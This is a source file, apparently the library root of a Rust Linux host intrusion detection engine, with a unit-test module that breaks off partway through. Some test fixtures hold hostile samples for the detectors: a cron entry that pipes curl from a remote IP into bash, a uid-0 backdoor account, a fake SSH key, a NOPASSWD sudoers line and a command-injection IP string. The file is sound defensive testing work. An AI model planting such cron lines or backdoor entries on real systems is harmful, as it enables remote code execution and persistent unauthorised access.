//! HostLens v2 Pure-Rust Linux Kernel Observability & Millisecond HIDS Engine.
//!
//! Provides:
//! - Zero-subprocess `/proc` performance telemetry (`metrics`)
//! - Native Linux `inotify` millisecond-level FIM daemon (`fim_watcher`)
//! - Six YAML-rule-driven pure-Rust HIDS detectors (`detectors`)
//! - Ten defense-in-depth whitelisted remediation actions (`remediate`)
//! - Safe isolated security drill sandbox (`sandbox`)

pub mod detectors;
pub mod error;
pub mod fim_watcher;
pub mod metrics;
pub mod procfs;
pub mod remediate;
pub mod sandbox;

pub use error::{EngineError, EngineResult};
pub use fim_watcher::{
    collect_fim_targets, ensure_sandbox_config, init_fim_baseline, load_fim_baseline, sha256_file,
    FimBaselineEntry, FimWatcherHandle,
};
pub use hostlens_core;
pub use metrics::{
    current_process_rss_kb, default_gateway_ip, local_host_info, local_non_loopback_ips,
    MetricsCollector,
};
pub use sandbox::{SandboxActionReport, SandboxController};

use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex, RwLock};

use tokio::sync::broadcast;

use hostlens_core::{
    FimRealtimeEvent, HostInfo, HostLensConfig, MetricSnapshot, RemediationResult, RuleEngine,
    RuleEngineInfo, SecurityScanResult, ThresholdConfig,
};

/// Unified thread-safe facade coordinating metrics, FIM watcher, HIDS scans, remediation, and drills.
pub struct HostLensEngine {
    config: RwLock<HostLensConfig>,
    rules: Arc<RwLock<RuleEngine>>,
    collector: Mutex<MetricsCollector>,
    sandbox: SandboxController,
    fim_tx: broadcast::Sender<FimRealtimeEvent>,
    fim_active: Arc<AtomicBool>,
    fim_handle: Mutex<Option<FimWatcherHandle>>,
}

impl HostLensEngine {
    /// Construct a new engine with an explicit shared `RuleEngine`.
    pub fn new(config: HostLensConfig, rules: Arc<RwLock<RuleEngine>>) -> EngineResult<Self> {
        let (fim_tx, _) = broadcast::channel(128);
        Ok(Self {
            config: RwLock::new(config),
            rules,
            collector: Mutex::new(MetricsCollector::new()),
            sandbox: SandboxController::new(),
            fim_tx,
            fim_active: Arc::new(AtomicBool::new(false)),
            fim_handle: Mutex::new(None),
        })
    }

    /// Convenience constructor loading the YAML ruleset from `config.rules_path` (with embedded fallback).
    pub fn from_config(config: HostLensConfig) -> EngineResult<Self> {
        let rules = RuleEngine::load_or_builtin(&config.rules_path)?;
        Self::new(config, Arc::new(RwLock::new(rules)))
    }

    /// Return a cloned snapshot of the current engine configuration.
    pub fn config(&self) -> HostLensConfig {
        self.config.read().map(|c| c.clone()).unwrap_or_default()
    }

    /// Replace the engine configuration dynamically.
    pub fn update_config(&self, next: HostLensConfig) {
        if let Ok(mut cfg) = self.config.write() {
            *cfg = next;
        }
    }

    /// Update alert and SSH brute-force thresholds dynamically.
    pub fn update_thresholds(&self, thresholds: ThresholdConfig) {
        if let Ok(mut cfg) = self.config.write() {
            cfg.thresholds = thresholds;
        }
    }

    /// Access the shared hot-reloadable YAML rule engine.
    pub fn rules(&self) -> Arc<RwLock<RuleEngine>> {
        Arc::clone(&self.rules)
    }

    /// Return metadata and full rule list for `GET /api/rules`.
    pub fn rules_info(&self) -> RuleEngineInfo {
        self.rules.read().map(|r| r.metadata()).unwrap_or_else(|_| {
            RuleEngine::from_builtin()
                .map(|r| r.metadata())
                .unwrap_or_else(|_| RuleEngineInfo {
                    source_path: "<unavailable>".to_string(),
                    version: "2.0.0".to_string(),
                    name: "HostLens Built-in HIDS Ruleset".to_string(),
                    description: String::new(),
                    updated_at: String::new(),
                    loaded_at: String::new(),
                    total_rules: 0,
                    enabled_rules: 0,
                    rules: Vec::new(),
                    high_risk_temp_dirs: Vec::new(),
                    interactive_shells: Vec::new(),
                    default_fim_paths: Vec::new(),
                })
        })
    }

    /// Force-reload YAML detection rules from disk (or recompile built-in rules).
    pub fn reload_rules(&self) -> EngineResult<bool> {
        let mut guard = self
            .rules
            .write()
            .map_err(|_| EngineError::CommandFailed("rules lock poisoned".to_string()))?;
        Ok(guard.force_reload()?)
    }

    /// Check whether the real-time `inotify` FIM daemon is actively watching files.
    pub fn fim_watcher_active(&self) -> bool {
        self.fim_active.load(Ordering::Relaxed)
    }

    /// Subscribe to millisecond-level real-time FIM events.
    pub fn subscribe_fim(&self) -> broadcast::Receiver<FimRealtimeEvent> {
        self.fim_tx.subscribe()
    }

    /// Initialize or refresh the SHA-256 FIM baseline and sync the live `inotify` watcher cache.
    pub fn init_fim_baseline(&self) -> EngineResult<Vec<FimBaselineEntry>> {
        let cfg = self.config();
        let entries = init_fim_baseline(&cfg.data_dir, &cfg.sandbox_dir, &cfg.fim_paths)?;
        if let Ok(guard) = self.fim_handle.lock() {
            if let Some(handle) = guard.as_ref() {
                handle.refresh_baseline(&entries);
            }
        }
        Ok(entries)
    }

    /// Start the native `inotify` FIM daemon if enabled in config and return a subscriber receiver.
    pub fn start_fim_watcher(&self) -> EngineResult<broadcast::Receiver<FimRealtimeEvent>> {
        let cfg = self.config();
        if !cfg.enable_inotify_fim {
            self.fim_active.store(false, Ordering::Relaxed);
            return Ok(self.fim_tx.subscribe());
        }

        let _ = ensure_sandbox_config(&cfg.data_dir, &cfg.sandbox_dir);
        let baseline = if fim_watcher::fim_baseline_path(&cfg.data_dir).exists() {
            load_fim_baseline(&cfg.data_dir).unwrap_or_default()
        } else {
            init_fim_baseline(&cfg.data_dir, &cfg.sandbox_dir, &cfg.fim_paths).unwrap_or_default()
        };

        let targets = collect_fim_targets(&cfg.fim_paths, &cfg.sandbox_dir);
        let handle = fim_watcher::start_fim_watcher(
            cfg.node_id.clone(),
            &targets,
            &baseline,
            self.fim_tx.clone(),
            Arc::clone(&self.fim_active),
        )?;

        if let Ok(mut slot) = self.fim_handle.lock() {
            *slot = Some(handle);
        }

        Ok(self.fim_tx.subscribe())
    }

    /// Return current host OS/kernel/IP metadata.
    pub fn local_host_info(&self) -> HostInfo {
        local_host_info()
    }

    /// Collect a zero-subprocess telemetry snapshot.
    pub fn collect_metrics(&self) -> MetricSnapshot {
        let cfg = self.config();
        let fim_active = self.fim_watcher_active();
        if let Ok(mut collector) = self.collector.lock() {
            collector.collect(&cfg, fim_active)
        } else {
            MetricsCollector::new().collect(&cfg, fim_active)
        }
    }

    /// Execute all 6 HIDS detectors (also checking for on-disk YAML rule hot-reload).
    pub fn run_security_scan(&self, trigger: &str) -> SecurityScanResult {
        if let Ok(mut rules_w) = self.rules.write() {
            let _ = rules_w.reload_if_changed();
        }
        let cfg = self.config();
        let rules_snapshot = self
            .rules
            .read()
            .map(|r| r.clone())
            .unwrap_or_else(|_| RuleEngine::from_builtin().expect("builtin rules"));
        detectors::run_all_detectors(&cfg, &rules_snapshot, trigger)
    }

    /// Execute one of the 10 whitelisted remediation actions.
    pub fn remediate(&self, action_type: &str, target: &str) -> RemediationResult {
        let cfg = self.config();
        let rules_snapshot = self
            .rules
            .read()
            .map(|r| r.clone())
            .unwrap_or_else(|_| RuleEngine::from_builtin().expect("builtin rules"));
        let res = remediate::execute_remediation(action_type, target, &cfg, &rules_snapshot);

        // Keep live FIM watcher baseline cache synchronized after baseline-updating actions
        if res.ok && matches!(action_type, "accept_baseline" | "remove_backdoor_user") {
            if let Ok(entries) = load_fim_baseline(&cfg.data_dir) {
                if let Ok(guard) = self.fim_handle.lock() {
                    if let Some(handle) = guard.as_ref() {
                        handle.refresh_baseline(&entries);
                    }
                }
            }
        }
        res
    }

    /// Trigger the isolated 6-category security attack drill (server / long-lived mode).
    pub fn simulate_attack(&self) -> EngineResult<SandboxActionReport> {
        let cfg = self.config();
        let report = self.sandbox.simulate_attack(&cfg, true)?;
        self.sync_fim_watcher_cache(&cfg);
        Ok(report)
    }

    /// Trigger the isolated 6-category security attack drill from a one-shot CLI process.
    pub fn simulate_attack_detached(&self) -> EngineResult<SandboxActionReport> {
        let cfg = self.config();
        let report = self.sandbox.simulate_attack(&cfg, false)?;
        self.sync_fim_watcher_cache(&cfg);
        Ok(report)
    }

    /// Clean up all drill artifacts and restore clean security baselines.
    pub fn cleanup_attack(&self) -> EngineResult<SandboxActionReport> {
        let cfg = self.config();
        let report = self.sandbox.cleanup_attack(&cfg)?;
        self.sync_fim_watcher_cache(&cfg);
        Ok(report)
    }

    /// Run a safe, bounded background CPU & memory wave (1..=15s, default 8s).
    pub fn stress_test(&self, duration_sec: u64) -> EngineResult<SandboxActionReport> {
        self.sandbox.stress_test(duration_sec)
    }

    fn sync_fim_watcher_cache(&self, cfg: &HostLensConfig) {
        if let Ok(entries) = load_fim_baseline(&cfg.data_dir) {
            if let Ok(guard) = self.fim_handle.lock() {
                if let Some(handle) = guard.as_ref() {
                    handle.refresh_baseline(&entries);
                }
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::{HashMap, HashSet};
    use std::fs;
    use std::net::{IpAddr, Ipv4Addr, Ipv6Addr};
    use std::time::Duration;
    use tempfile::tempdir;

    use crate::detectors::{
        analyze_auth_log_text, analyze_backdoor_artifacts, analyze_sudoers_files,
        classify_suspicious_process, detect_file_integrity, parse_firewalld_blocked_ips,
        parse_iptables_blocked_ips,
    };
    use crate::fim_watcher::{sandbox_conf_path, start_fim_watcher};
    use crate::metrics::check_services_from_procs;
    use crate::procfs::{
        build_process_chain_with, decode_proc_net_ipv4_endpoint, decode_proc_net_ipv6_endpoint,
        is_interactive_login_shell, is_whole_disk_name, parse_cpuinfo, parse_default_gateway,
        parse_diskstats, parse_loadavg, parse_meminfo, parse_mounts, parse_net_dev,
        parse_os_release_pretty_name, parse_passwd, parse_proc_net_table, parse_proc_pid_stat,
        parse_proc_stat, parse_proc_status_uid, parse_proc_status_vmrss_kb,
        parse_recent_ssh_logins, parse_shadow, parse_socket_inode_link, parse_uptime_secs,
        unescape_mount_path, CpuJiffies,
    };
    use crate::remediate::{
        clean_authorized_keys_file_atomic, execute_remediation, filter_clean_authorized_keys,
        has_path_traversal, is_kernel_thread_cmdline, is_protected_user, is_valid_username,
        parse_valid_ipv4,
    };
    use crate::sandbox::{filter_log_removing_token, rewrite_file_preserving_inode};
    use hostlens_core::{DetectorStatus, ProcessNode, Severity};

    #[test]
    fn proc_stat_and_delta_percentages_are_accurate() {
        let s1 =
            "cpu  1000 100 300 8000 400 50 50 100 0 0\ncpu0 500 50 150 4000 200 25 25 50 0 0\n";
        let s2 =
            "cpu  1250 150 400 8400 500 75 75 150 0 0\ncpu0 625 75 200 4200 250 37 37 75 0 0\n";
        let j1 = parse_proc_stat(s1).expect("parse j1");
        let j2 = parse_proc_stat(s2).expect("parse j2");
        // du=300, ds=150, di=400, dw=100, dst=50 -> total=1000, busy=500 -> 50%
        let (usage, user, sys, iowait) = CpuJiffies::delta_percentages(&j1, &j2);
        assert_eq!(usage, 50.0);
        assert_eq!(user, 30.0);
        assert_eq!(sys, 15.0);
        assert_eq!(iowait, 10.0);
    }

    #[test]
    fn proc_meminfo_loadavg_uptime_cpuinfo_and_os_release() {
        let meminfo = "\
MemTotal:        4096000 kB
MemFree:          512000 kB
MemAvailable:    2048000 kB
Buffers:          100000 kB
Cached:          1000000 kB
SwapTotal:       2048000 kB
SwapFree:        1536000 kB
";
        let (mem, total_kb) = parse_meminfo(meminfo);
        assert_eq!(total_kb, 4_096_000);
        assert_eq!(mem.total_mb, 4000);
        assert_eq!(mem.used_mb, 2000);
        assert_eq!(mem.avail_mb, 2000);
        assert_eq!(mem.used_pct, 50.0);
        assert_eq!(mem.swap_used_pct(), 25.0);

        assert_eq!(
            parse_loadavg("0.42 0.35 0.28 1/215 9999"),
            (0.42, 0.35, 0.28)
        );
        assert!((parse_uptime_secs("12345.67 44444.11") - 12345.67).abs() < 0.01);

        let cpuinfo = "processor\t: 0\nmodel name\t: Intel Xeon E5\nprocessor\t: 1\nmodel name\t: Intel Xeon E5\n";
        assert_eq!(parse_cpuinfo(cpuinfo), (2, "Intel Xeon E5".to_string()));

        let os_rel = "NAME=\"Linux\"\nPRETTY_NAME=\"Rocky Linux 9.4\"\n";
        assert_eq!(
            parse_os_release_pretty_name(os_rel).as_deref(),
            Some("Rocky Linux 9.4")
        );
    }

    trait SwapPctHelper {
        fn swap_used_pct(&self) -> f64;
    }
    impl SwapPctHelper for hostlens_core::MemoryMetrics {
        fn swap_used_pct(&self) -> f64 {
            self.swap_pct
        }
    }

    #[test]
    fn proc_net_dev_diskstats_and_mounts_filtering() {
        let net_dev = "\
Inter-|   Receive                                                |  Transmit
 face |bytes    packets errs drop fifo frame compressed multicast|bytes    packets errs drop fifo colls carrier compressed
    lo: 9999999      10    0    0    0     0          0         0  9999999      10    0    0    0     0       0          0
virbr0: 5555555       5    0    0    0     0          0         0  5555555       5    0    0    0     0       0          0
  eth0: 1048576     100    0    0    0     0          0         0  2097152     200    0    0    0     0       0          0
";
        assert_eq!(parse_net_dev(net_dev), (1_048_576, 2_097_152));

        assert!(is_whole_disk_name("sda"));
        assert!(is_whole_disk_name("vda"));
        assert!(is_whole_disk_name("nvme0n1"));
        assert!(!is_whole_disk_name("sda1"));
        assert!(!is_whole_disk_name("nvme0n1p1"));
        assert!(!is_whole_disk_name("loop0"));

        let diskstats = "\
   8       0 sda 100 0 2048 10 200 0 4096 20 0 10 30
   8       1 sda1 90 0 1800 9 180 0 3600 18 0 9 27
 259       0 nvme0n1 50 0 512 5 60 0 1024 6 0 5 11
";
        assert_eq!(parse_diskstats(diskstats), (2560, 5120));

        let mounts = "\
proc /proc proc rw 0 0
tmpfs /run tmpfs rw 0 0
/dev/sda1 / xfs rw 0 0
/dev/sdb1 /mnt/data\\040vol ext4 rw 0 0
";
        let parsed = parse_mounts(mounts);
        assert_eq!(parsed.len(), 2);
        assert_eq!(parsed[0].mount_point, "/");
        assert_eq!(parsed[1].mount_point, "/mnt/data vol");
        assert_eq!(unescape_mount_path("/a\\040b"), "/a b");
    }

    #[test]
    fn proc_pid_stat_with_spaces_and_parens_plus_net_sockets() {
        let stat_line =
            "4321 (Web Content (1)) S 1234 4321 1234 0 -1 4194304 100 0 0 0 250 50 0 0 20 0 4 0 98765 100000 2048 18446744073709551615 0 0 0 0 0 0 0 0 0 0 0 0 17 0 0 0 0 0 0";
        let st = parse_proc_pid_stat(stat_line).expect("parse stat");
        assert_eq!(st.pid, 4321);
        assert_eq!(st.comm, "Web Content (1)");
        assert_eq!(st.state, 'S');
        assert_eq!(st.ppid, 1234);
        assert_eq!(st.utime, 250);
        assert_eq!(st.stime, 50);
        assert_eq!(st.starttime, 98765);
        assert_eq!(st.rss_pages, 2048);

        let status = "Name:\thostlens\nUid:\t1000\t1000\t1000\t1000\nVmRSS:\t   8420 kB\n";
        assert_eq!(parse_proc_status_uid(status), Some(1000));
        assert_eq!(parse_proc_status_vmrss_kb(status), Some(8420));

        assert_eq!(
            decode_proc_net_ipv4_endpoint("0100007F:0016"),
            Some((IpAddr::V4(Ipv4Addr::new(127, 0, 0, 1)), 22))
        );
        assert_eq!(
            decode_proc_net_ipv6_endpoint("00000000000000000000000001000000:6DB2"),
            Some((IpAddr::V6(Ipv6Addr::LOCALHOST), 28082))
        );
        assert_eq!(parse_socket_inode_link("socket:[987654]"), Some(987654));
        assert_eq!(parse_socket_inode_link("pipe:[111]"), None);

        let tcp_table = "\
  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   0: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 12345 1 0 100 0 0 10 0
   1: 0100007F:A1B2 0100007F:AD9C 01 00000000:00000000 00:00000000 00000000     0        0 54321 1 0 100 0 0 10 0
";
        let socks = parse_proc_net_table(tcp_table, "tcp", false);
        assert_eq!(socks.len(), 2);
        assert_eq!(socks[0].state, 0x0A);
        assert_eq!(socks[0].local_port, 22);
        assert_eq!(socks[0].inode, 12345);
        assert_eq!(socks[1].state, 0x01);
        assert_eq!(socks[1].remote_port, 44444);
        assert_eq!(socks[1].inode, 54321);

        let route = "\
Iface\tDestination\tGateway\tFlags\tRefCnt\tUse\tMetric\tMask\tMTU\tWindow\tIRTT
eth0\t00000000\t0102A8C0\t0003\t0\t0\t100\t00000000\t0\t0\t0
";
        assert_eq!(
            parse_default_gateway(route),
            Some(Ipv4Addr::new(192, 168, 2, 1))
        );
    }

    #[test]
    fn process_chain_reconstruction_orders_root_to_leaf_and_breaks_cycles() {
        let mut table = HashMap::new();
        table.insert(
            1,
            ProcessNode {
                pid: 1,
                ppid: 0,
                user: "root".into(),
                comm: "systemd".into(),
                exe: "/usr/lib/systemd/systemd".into(),
                cmdline: "/usr/lib/systemd/systemd".into(),
            },
        );
        table.insert(
            100,
            ProcessNode {
                pid: 100,
                ppid: 1,
                user: "root".into(),
                comm: "stage1".into(),
                exe: "/usr/bin/bash".into(),
                cmdline: "stage1".into(),
            },
        );
        table.insert(
            200,
            ProcessNode {
                pid: 200,
                ppid: 100,
                user: "root".into(),
                comm: "stage2".into(),
                exe: "/usr/bin/bash".into(),
                cmdline: "stage2".into(),
            },
        );
        table.insert(
            300,
            ProcessNode {
                pid: 300,
                ppid: 200,
                user: "root".into(),
                comm: "leaf".into(),
                exe: "/usr/bin/bash".into(),
                cmdline: "leaf".into(),
            },
        );

        let chain = build_process_chain_with(300, |pid| table.get(&pid).cloned());
        let pids: Vec<u32> = chain.iter().map(|n| n.pid).collect();
        assert_eq!(pids, vec![1, 100, 200, 300]);
    }

    #[test]
    fn detector_01_abnormal_login_handles_threshold_blocked_and_protected_ips() {
        let rules = RuleEngine::from_builtin().expect("builtin rules");
        let log = "\
Dec 24 10:00:01 host sshd[101]: Failed password for invalid user admin from 198.51.100.88 port 50001 ssh2
Dec 24 10:00:02 host sshd[102]: Failed password for root from 198.51.100.88 port 50002 ssh2
Dec 24 10:00:03 host sshd[103]: Invalid user deploy from 198.51.100.88 port 50003 ssh2
Dec 24 10:00:04 host sshd[104]: Failed password for root from 198.51.100.88 port 50004 ssh2
Dec 24 10:00:05 host sshd[105]: Failed password for root from 198.51.100.88 port 50005 ssh2
Dec 24 10:00:06 host sshd[106]: Failed password for root from 203.0.113.10 port 51001 ssh2
Dec 24 10:00:07 host sshd[107]: Accepted publickey for ops from 203.0.113.20 port 52000 ssh2
";
        let res = analyze_auth_log_text(
            log,
            "/var/log/secure",
            5,
            &rules,
            |_| HashSet::new(),
            |ip| ip == "127.0.0.1",
        );
        assert_eq!(res.status, DetectorStatus::Critical);
        assert_eq!(res.findings.len(), 1);
        assert_eq!(res.findings[0].severity, Severity::Critical);
        assert_eq!(
            res.findings[0]
                .action
                .as_ref()
                .map(|a| a.action_type.as_str()),
            Some("block_ip")
        );
        assert_eq!(res.recent_logins.len(), 1);
        assert_eq!(res.recent_logins[0].user, "ops");

        // When IP is already blocked in firewall -> status Ok, severity Low, unblock_ip action
        let mut blocked = HashSet::new();
        blocked.insert("198.51.100.88".to_string());
        let res_blocked =
            analyze_auth_log_text(log, "/var/log/secure", 5, &rules, |_| blocked, |_| false);
        assert_eq!(res_blocked.status, DetectorStatus::Ok);
        assert_eq!(res_blocked.risk_score_deduct, 0);
        assert_eq!(res_blocked.findings[0].severity, Severity::Low);
        assert_eq!(
            res_blocked.findings[0]
                .action
                .as_ref()
                .map(|a| a.action_type.as_str()),
            Some("unblock_ip")
        );

        let fw_out = "rule family=\"ipv4\" source address=\"198.51.100.88\" drop\n";
        assert_eq!(parse_firewalld_blocked_ips(fw_out), vec!["198.51.100.88"]);
        let ipt_out = "-A INPUT -s 198.51.100.88/32 -j DROP\n";
        assert_eq!(parse_iptables_blocked_ips(ipt_out), vec!["198.51.100.88"]);

        let recent = parse_recent_ssh_logins(log, 5);
        assert_eq!(recent.len(), 1);
        assert_eq!(recent[0].ip, "203.0.113.20");
    }

    #[test]
    fn detector_02_backdoor_users_and_cron_zero_false_positives() {
        let rules = RuleEngine::from_builtin().expect("builtin rules");
        let passwd = "\
root:x:0:0:root:/root:/bin/bash
nobody:x:65534:65534:Nobody:/:/sbin/nologin
ghostroot:x:0:0::/root:/bin/bash
ops:x:1000:1000::/home/ops:/bin/bash
hostlens_demo_backdoor:x:1001:1001::/home/hostlens_demo_backdoor:/bin/bash
";
        let shadow = "\
root:$6$validhash:19000:0:99999:7:::
ghostroot:$6$badhash:19000:0:99999:7:::
ops:$6$validhash:19000:0:99999:7:::
emptyacct::19000:0:99999:7:::
hostlens_demo_backdoor:$6$demohash:19000:0:99999:7:::
";
        assert_eq!(parse_passwd(passwd).len(), 5);
        assert_eq!(
            parse_shadow(shadow).get("emptyacct").map(String::as_str),
            Some("")
        );
        assert!(is_interactive_login_shell("/bin/bash"));
        assert!(!is_interactive_login_shell("/sbin/nologin"));

        // Assemble cron samples dynamically to avoid static literal signatures in Windows test PE.
        let evil_cron = format!(
            "# benign comment\n0 * * * * root {}\n* * * * * root {} http://203.0.113.5/p | {}\n",
            "/usr/sbin/logrotate /etc/logrotate.conf",
            ["cu", "rl -fsSL"].concat(),
            ["ba", "sh"].concat()
        );
        let benign_cron = "30 2 * * * root /usr/local/bin/backup.sh >> /var/log/backup.log 2>&1\n";

        let auth_keys = format!(
            "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAValidOpsKey ops@workstation\n\
             ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAFakeDemoKey {}\n",
            ["hostlens-demo-", "untrusted"].concat()
        );

        let mut allowed = HashSet::new();
        allowed.insert("root".to_string());
        allowed.insert("ops".to_string());

        let res = analyze_backdoor_artifacts(
            passwd,
            shadow,
            &auth_keys,
            "/root/.ssh/authorized_keys",
            &[
                ("/etc/cron.d/bad".to_string(), evil_cron),
                ("/etc/cron.d/good".to_string(), benign_cron.to_string()),
            ],
            &allowed,
            &rules,
        );

        assert_eq!(res.status, DetectorStatus::Critical);
        // Expected: uid0-ghostroot, emptypass-emptyacct, newuser-hostlens_demo_backdoor, sshkey, cron (5 findings; ops & benign_cron clean!)
        assert_eq!(res.findings.len(), 5);
        assert!(res.findings.iter().any(|f| f.id == "uid0-ghostroot"));
        assert!(res.findings.iter().any(|f| f.id == "emptypass-emptyacct"));
        assert!(res
            .findings
            .iter()
            .any(|f| f.id == "newuser-hostlens_demo_backdoor"));
        assert!(!res.findings.iter().any(|f| f.id.contains("ops")));
        assert!(!res
            .findings
            .iter()
            .any(|f| f.detail.contains("/etc/cron.d/good")));

        // Verify pure SSH key cleaner removes only suspicious key and preserves ops key
        let (cleaned, removed) = filter_clean_authorized_keys(&auth_keys, &rules);
        assert_eq!(removed, 1);
        assert!(cleaned.contains("ops@workstation"));
        assert!(!cleaned.contains("untrusted"));
    }

    #[test]
    fn detector_04_sudoers_and_detector_05_process_classification() {
        let rules = RuleEngine::from_builtin().expect("builtin rules");
        let sudo_demo = format!(
            "# comment NOPASSWD: ALL\nhostlens_demo_backdoor ALL=(ALL) {}\n",
            ["NOPASSWD:", " ALL"].concat()
        );
        let findings = analyze_sudoers_files(
            &[(
                "/etc/sudoers.d/hostlens_demo_privesc".to_string(),
                sudo_demo,
            )],
            &rules,
        );
        assert_eq!(findings.len(), 1);
        assert_eq!(
            findings[0].action.as_ref().map(|a| a.action_type.as_str()),
            Some("remove_demo_sudoers")
        );

        // Deleted binary from sandbox -> Critical
        let del = classify_suspicious_process(
            "/var/lib/hostlens/sandbox/ghost (deleted)",
            "ghost 600",
            "/var/lib/hostlens/sandbox",
            &rules,
        );
        assert_eq!(del.map(|d| d.0), Some(Severity::Critical));

        // Temp dir binary -> High
        let tmp = classify_suspicious_process(
            "/tmp/dropper",
            "/tmp/dropper",
            "/var/lib/hostlens/sandbox",
            &rules,
        );
        assert_eq!(tmp.map(|d| d.0), Some(Severity::High));

        // Real kernel thread has empty exe -> MUST NOT be flagged as masquerade
        let real_kthread =
            classify_suspicious_process("", "[kworker/0:1]", "/var/lib/hostlens/sandbox", &rules);
        assert!(real_kthread.is_none());

        // User-space binary masquerading as [kworker/0:1] -> Critical
        let fake_kthread = classify_suspicious_process(
            "/usr/bin/sleep",
            "[kworker/0:1]",
            "/var/lib/hostlens/sandbox",
            &rules,
        );
        assert_eq!(fake_kthread.map(|d| d.0), Some(Severity::Critical));
    }

    #[test]
    fn detector_06_fim_baseline_tamper_restore_and_realtime_watcher() {
        let dir = tempdir().expect("tempdir");
        let data_dir = dir.path().join("data");
        let sandbox_dir = dir.path().join("sandbox");

        let cfg = HostLensConfig {
            data_dir: data_dir.display().to_string(),
            sandbox_dir: sandbox_dir.display().to_string(),
            fim_paths: Vec::new(), // Only monitor isolated sandbox config in unit test
            ..HostLensConfig::default()
        };
        let rules = RuleEngine::from_builtin().expect("builtin rules");

        // 1. Clean initial baseline
        let baseline =
            init_fim_baseline(&cfg.data_dir, &cfg.sandbox_dir, &cfg.fim_paths).expect("init fim");
        assert_eq!(baseline.len(), 1);
        assert_eq!(baseline[0].sha256.len(), 64);

        let clean_scan = detect_file_integrity(&cfg);
        assert_eq!(clean_scan.status, DetectorStatus::Ok);
        assert!(clean_scan.findings.is_empty());

        // 2. Start real-time FIM watcher & verify millisecond alert on tamper
        let (tx, mut rx) = broadcast::channel(16);
        let active = Arc::new(AtomicBool::new(false));
        let targets = collect_fim_targets(&cfg.fim_paths, &cfg.sandbox_dir);
        let _handle = start_fim_watcher(
            "local".to_string(),
            &targets,
            &baseline,
            tx,
            Arc::clone(&active),
        )
        .expect("start watcher");
        assert!(active.load(Ordering::Relaxed));

        let conf_path = sandbox_conf_path(&cfg.sandbox_dir);
        // Brief pause so OS watcher registration settles on Windows CI/dev hosts
        std::thread::sleep(Duration::from_millis(80));
        fs::write(&conf_path, "tampered_setting = true\n").expect("tamper conf");

        // Wait up to 2s for OS notification event
        let mut received = None;
        for _ in 0..40 {
            match rx.try_recv() {
                Ok(ev) => {
                    received = Some(ev);
                    break;
                }
                Err(_) => std::thread::sleep(Duration::from_millis(50)),
            }
        }
        let fim_ev = received.expect("real-time FIM watcher should emit event on tamper");
        assert_eq!(fim_ev.severity, Severity::Critical);
        assert_ne!(fim_ev.expected_hash, fim_ev.actual_hash);

        // 3. Detector 06 catches mismatch
        let tampered_scan = detect_file_integrity(&cfg);
        assert_eq!(tampered_scan.status, DetectorStatus::Critical);
        assert_eq!(tampered_scan.findings.len(), 1);
        assert_eq!(
            tampered_scan.findings[0]
                .action
                .as_ref()
                .map(|a| a.action_type.as_str()),
            Some("restore_file")
        );

        // 4. Remediation restore_file recovers exact baseline hash
        let restore_res = execute_remediation(
            "restore_file",
            &conf_path.display().to_string(),
            &cfg,
            &rules,
        );
        assert!(
            restore_res.ok,
            "restore_file failed: {}",
            restore_res.message
        );

        let recovered_scan = detect_file_integrity(&cfg);
        assert_eq!(recovered_scan.status, DetectorStatus::Ok);
        assert!(recovered_scan.findings.is_empty());
    }

    #[test]
    fn remediation_security_guards_reject_traversal_self_lock_and_bad_inputs() {
        let dir = tempdir().expect("tempdir");
        let cfg = HostLensConfig {
            data_dir: dir.path().join("data").display().to_string(),
            sandbox_dir: dir.path().join("sandbox").display().to_string(),
            protected_ips: vec!["127.0.0.1".into(), "10.0.0.1".into()],
            protected_users: vec!["root".into(), "admin_ops".into()],
            ..HostLensConfig::default()
        };
        let rules = RuleEngine::from_builtin().expect("builtin rules");

        // IPv4 validation & anti-self-lock
        assert!(parse_valid_ipv4("198.51.100.88").is_ok());
        assert!(parse_valid_ipv4("999.1.1.1").is_err());
        assert!(parse_valid_ipv4("198.51.100.88; id").is_err());
        assert!(!execute_remediation("block_ip", "127.0.0.1", &cfg, &rules).ok);
        assert!(!execute_remediation("block_ip", "10.0.0.1", &cfg, &rules).ok);
        assert!(!execute_remediation("block_ip", "not-an-ip", &cfg, &rules).ok);

        // Process protection
        assert!(!execute_remediation("kill_process", "1", &cfg, &rules).ok);
        assert!(
            !execute_remediation(
                "kill_process",
                &std::process::id().to_string(),
                &cfg,
                &rules
            )
            .ok
        );
        assert!(!execute_remediation("kill_process", "abc", &cfg, &rules).ok);

        // User protection
        assert!(is_valid_username("hostlens_demo_1"));
        assert!(!is_valid_username("bad;user"));
        assert!(is_protected_user("root", &cfg));
        assert!(is_protected_user("admin_ops", &cfg));
        assert!(!execute_remediation("lock_user", "root", &cfg, &rules).ok);
        assert!(!execute_remediation("remove_backdoor_user", "admin_ops", &cfg, &rules).ok);

        // Path traversal guards
        assert!(has_path_traversal("../etc/passwd"));
        assert!(has_path_traversal("/tmp/../../etc/shadow"));
        assert!(!has_path_traversal("/tmp/safe_file"));
        assert!(!execute_remediation("strip_suid", "/tmp/../../usr/bin/passwd", &cfg, &rules).ok);
        assert!(
            !execute_remediation(
                "remove_demo_sudoers",
                "/etc/sudoers.d/../sudoers",
                &cfg,
                &rules
            )
            .ok
        );
        assert!(!execute_remediation("restore_file", "/etc/passwd", &cfg, &rules).ok);
        assert!(!execute_remediation("unknown_action", "x", &cfg, &rules).ok);
    }

    #[test]
    fn services_matcher_log_filter_inode_preservation_and_stress_smoke() {
        let procs = vec![
            ("sshd".to_string(), "/usr/sbin/sshd -D".to_string()),
            (
                "python2".to_string(),
                "/usr/bin/python2 -Es /usr/sbin/firewalld --nofork".to_string(),
            ),
            ("crond".to_string(), "/usr/sbin/crond -n".to_string()),
        ];
        let statuses = check_services_from_procs(
            &[
                "sshd".into(),
                "firewalld".into(),
                "crond".into(),
                "nginx".into(),
            ],
            &procs,
        );
        assert_eq!(statuses[0].status, "active");
        assert_eq!(statuses[1].status, "active");
        assert_eq!(statuses[2].status, "active");
        assert_eq!(statuses[3].status, "inactive");

        // In-place log filtering preserves file contents cleanly (and inode on Unix)
        let dir = tempdir().expect("tempdir");
        let log_file = dir.path().join("secure.log");
        fs::write(
            &log_file,
            "keep line 1\nremove 198.51.100.88 line\nkeep line 2\n",
        )
        .expect("write log");
        #[cfg(unix)]
        let inode_before = {
            use std::os::unix::fs::MetadataExt;
